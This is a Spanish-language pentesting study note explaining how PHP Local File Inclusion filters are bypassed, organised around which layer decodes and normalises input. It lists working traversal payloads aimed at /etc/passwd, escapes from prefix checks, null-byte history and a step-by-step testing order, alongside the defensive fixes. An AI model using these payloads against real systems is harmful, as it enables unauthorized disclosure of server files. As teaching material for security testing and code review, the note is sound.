---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - File-Inclusion
Descripción: "Qué capa decodifica y qué capa normaliza decide qué bypass funciona: el modelo que explica por qué el URL-encoding engaña al WAF y no al filtro de la app"
Fecha de actualización: 2026-12-15
Nota previa: "[[01 - Local File Inclusion (LFI)]]"
Nota siguiente: "[[03 - File Inclusion fuera de PHP - Java, Node, Python y .NET]]"
Area: "[[File Inclusion.base|File Inclusion]]"
---

Cuando la app filtra la ruta, los payloads básicos de [[01 - Local File Inclusion (LFI)|LFI]] dejan de funcionar y empieza el trabajo de verdad. El error habitual es lanzar una *wordlist* de bypasses y ver qué pega. <mark style="background: #ADCCFFA6;">Lo que decide qué bypass funciona es **el orden en que las capas decodifican y normalizan** la entrada</mark>, y ese modelo se razona en treinta segundos una vez lo tienes.

# El modelo: quién decodifica y en qué punto

Una petición atraviesa cuatro puntos donde la cadena puede cambiar, y cada filtro vive en uno de ellos:

```mermaid
flowchart TD
    A["1 · URI cruda<br/>?file=%2e%2e%2fetc/passwd"] --> B["2 · WAF<br/>inspecciona (normalmente) la URI cruda"]
    B --> C["3 · PHP puebla $_GET<br/>decodifica → '../etc/passwd'"]
    C --> D["4 · Filtro de la aplicación<br/>opera sobre el valor YA decodificado"]
    D --> E["5 · include() / open()<br/>el SO normaliza la ruta"]
```

El punto 3 es el que casi todo el material pasa por alto, y es el que invalida medio repertorio clásico.

> [!warning]+ El URL-encoding de un parámetro **no** engaña al filtro de la aplicación
> El manual de PHP lo dice sin rodeos: *"The values in `$_GET` are automatically passed through `urldecode()`"*. Es decir, `?language=%2e%2e%2f` llega a `$_GET['language']` como <mark style="background: #FF5582A6;">`../`, ya decodificado</mark>.
>
> Consecuencia: contra un `str_replace('../', '', $_GET['language'])`, codificar los puntos **no sirve de nada** — el filtro ve exactamente el mismo `../` que vería sin codificar. Lo que el URL-encoding sortea es:
> - un **WAF** que inspecciona la URI cruda (la mayoría),
> - un filtro aplicado a `$_SERVER['REQUEST_URI']` en lugar de a `$_GET`,
> - una capa intermedia (proxy, *gateway*) que valida antes de que PHP decodifique.
>
> Y el doble encoding (`%252e%252e%252f`) funciona en un único escenario concreto: cuando **la propia aplicación vuelve a decodificar**. El manual de `urldecode()` marca ese patrón como peligroso: *"The superglobals `$_GET` and `$_REQUEST` are already decoded. Using `urldecode()` on an element in `$_GET` or `$_REQUEST` could have unexpected and dangerous results"*. <mark style="background: #8000E1A6;">Así que un `urldecode($_GET['x'])` en el código no es un detalle: **es el bug**</mark>, y en una revisión de código es lo primero que hay que buscar.

El corolario práctico: antes de probar nada, averigua **dónde** está el filtro. Si la respuesta a `../` y a `%2e%2e%2f` es idéntica, el filtro está en el punto 4 y la codificación no te va a ayudar; si una pasa y la otra no, está en el 2 o el 3.

# Filtros no recursivos

El filtro más común, y el que sí se rompe con la cadena correcta:

```php
$language = str_replace('../', '', $_GET['language']);
```

Su fallo es estructural: <mark style="background: #FF5582A6;">ejecuta una sola pasada</mark>. Basta construir el payload de modo que el residuo de la sustitución vuelva a ser `../`.

| Payload | Filtro que elimina | Resultado tras filtrar |
| - | - | - |
| `....//` | `../` | `../` |
| `..././` | `../` | `../` |
| `....\/` | `..\` (Windows) | `../` |
| `..//..//` | `../` | `//` → a menudo sigue valiendo |
| `.....///` | `../` ×2 | `../` |
| `..%c0%af` | — | Overlong UTF-8, rechazado por PHP y Apache modernos |

La regla general para construirlos: <mark style="background: #FFB8EBA6;">intercala el patrón prohibido **dentro de sí mismo**</mark>. Si el filtro borra `X`, el payload es `aXb` donde `a+b == X`. Vale igual contra `str_replace('..','')` (payload `....`), contra `str_replace('/','')` (payload `//`) y contra una lista de varios patrones aplicados en secuencia, siempre que el orden de aplicación deje un residuo útil.

> [!tip]+ Cómo deducir el filtro exacto en tres peticiones
> 1. `..././etc/passwd` — si funciona, el filtro es no recursivo sobre `../`.
> 2. `....//etc/passwd` — confirma lo anterior con otra forma.
> 3. `..%2fetc/passwd` — si esta sí y las anteriores no, el filtro es sobre la barra literal y hay una decodificación extra en juego.
>
> Comparar las **longitudes de respuesta** entre las tres te dice más que el código de estado: un filtro que deja la ruta rota devuelve el mismo error que un fichero inexistente.

# Prefijos, sufijos y comprobaciones de pertenencia

La segunda familia: la app no borra nada, comprueba.

```php
// Solo valida el PRINCIPIO
if (preg_match('/^\.\/languages\/.+$/', $_GET['language'])) {
    include($_GET['language']);
}
```

Como el ancla `^` solo fija el prefijo, se satisface y se escapa desde ahí:

```text
?language=./languages/../../../../etc/passwd
```

Variantes del mismo error, por si el regex cambia:

| Comprobación | Bypass |
| - | - |
| `^/var/www/` (prefijo) | `/var/www/../../etc/passwd` |
| `strpos($p, '/var/www') === 0` | Idéntico al anterior |
| `strpos($p, '/var/www') !== false` (pertenencia, **sin posición**) | `/etc/passwd#/var/www` o `/etc/passwd?/var/www` según el *sink*; en un `include` local, `/../../etc/passwd/../../var/www` |
| `str_ends_with($p, '.php')` | `/etc/passwd` no pasa; hay que ir a wrappers |
| Allowlist por `in_array` | No se sortea: es el control correcto |

<mark style="background: #FFB86CA6;">La comprobación de pertenencia sin posición es la más débil de todas</mark>, porque admite que la cadena aprobada aparezca en cualquier punto, incluido después del objetivo real.

# La extensión añadida

El caso de `include($_GET['language'] . ".php")`. Dos técnicas históricas la sorteaban y hoy no funcionan, pero conviene saber **exactamente** qué las mató porque siguen apareciendo en objetivos *legacy*:

- **Null byte.** El registro de [`CVE-2006-7243`](https://cveawg.mitre.org/api/cve/CVE-2006-7243) lo describe con precisión: *"PHP before 5.3.4 accepts the `\0` character in a pathname, which might allow context-dependent attackers to bypass intended access restrictions by placing a safe file extension after this character, as demonstrated by `.php\0.jpg` at the end of the argument to the `file_exists` function"*. El mecanismo es el mismo que en los [[04 - Bypass de whitelist y doble extensión|file uploads]]: una capa en C trata el `\0` como fin de cadena. El manual de PHP sigue documentando el fenómeno de fondo —*"As null bytes denote the end of a string in C, strings containing them won't be considered entirely but rather only until a null byte occurs"*— precisamente porque es una clase de bug que reaparece.
- **Path truncation.** Rellenar con `/./././…` hasta pasar el límite de longitud para que la `.php` final quedara fuera.

> [!important]+ Dónde para la verificación, y qué hacer hoy
> El registro del CVE acota el null byte a *"before 5.3.4"* —y, ojo, el propio registro **no tiene un campo de versión corregida**: el `5.3.4` sale de la descripción—. Para el **path truncation** no he localizado en el ChangeLog oficial la versión exacta que lo cambió: se repite "5.3.4" en todas las guías, pero no lo he podido confirmar contra fuente primaria, así que no lo afirmo.
>
> <mark style="background: #FF5582A6;">Contra un servidor moderno, la extensión añadida no se quita: se rodea</mark>. El camino real es `php://filter` para [[05 - PHP wrappers I - php filter y disclosure de código|leer el código fuente]] —que sí termina en `.php` y por tanto encaja con la concatenación— o [[06 - PHP wrappers II - RCE y filter chains|filter chains]] para RCE. El `?` y el `#` que truncan la extensión solo valen cuando el *sink* interpreta una **URL**, no una ruta de fichero, lo que remite a [[07 - Remote File Inclusion (RFI)|RFI]].

# Normalización del sistema operativo

El último punto de la cadena, y el que explica varios "funciona y no sé por qué". El SO normaliza antes de abrir, así que estas formas son equivalentes a `/etc/passwd` y pueden no coincidir con un filtro que compare cadenas:

```text
/etc/passwd
/etc//passwd                 barras repetidas
/etc/./passwd                componente "."
/etc/../etc/passwd           ida y vuelta
//etc/passwd                 barra doble inicial
/etc/passwd/.                "." final — pasa en Linux, falla en algunos validadores
```

<mark style="background: #8000E1A6;">Un validador que compara la cadena recibida con una lista literal pierde contra cualquiera de estas</mark>; uno que canonicaliza primero (`realpath()` en PHP, `getCanonicalPath()` en Java, `safe_join` en Python) y compara después, no. Esa es exactamente la distinción que se desarrolla en [[07 - Canonicalización de rutas y errores verbosos|canonicalización de rutas]].

# Orden de pruebas recomendado

```text
1. ../../../../etc/passwd            línea base: ¿hay filtro?
2. /etc/passwd                       ¿acepta ruta absoluta? → se acabó el problema
3. ..././  y  ....//                 ¿filtro no recursivo?
4. ./<dir-aprobado>/../../etc/passwd ¿comprobación de prefijo?
5. %2e%2e%2f  (comparar con el 1)    ¿el filtro está en el WAF o en la app?
6. %252e%252e%252f                   solo si hay un urldecode() extra en el código
7. /etc//passwd, /etc/./passwd       ¿compara cadenas sin canonicalizar?
8. php://filter/...                  si todo lo anterior falla pero el sink es un include
```

> [!info]+ Fuentes
> - [php.net — `$_GET`](https://www.php.net/manual/en/reserved.variables.get.php) (*"automatically passed through `urldecode()`"*) y [`urldecode()`](https://www.php.net/manual/en/function.urldecode.php) (la advertencia sobre volver a decodificar un superglobal)
> - [`CVE-2006-7243`](https://cveawg.mitre.org/api/cve/CVE-2006-7243) (null byte, descripción verbatim) · [php.net — Null bytes related issues](https://www.php.net/manual/en/security.filesystem.nullbytes.php)
> - [PortSwigger — File path traversal](https://portswigger.net/web-security/file-path-traversal) (laboratorios por tipo de filtro) · [PayloadsAllTheThings — Directory Traversal](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Directory%20Traversal)

Antes de ir a los wrappers, conviene cerrar un hueco: todo lo anterior asume PHP. Fuera de PHP el bug cambia de forma, y de severidad: [[03 - File Inclusion fuera de PHP - Java, Node, Python y .NET]].
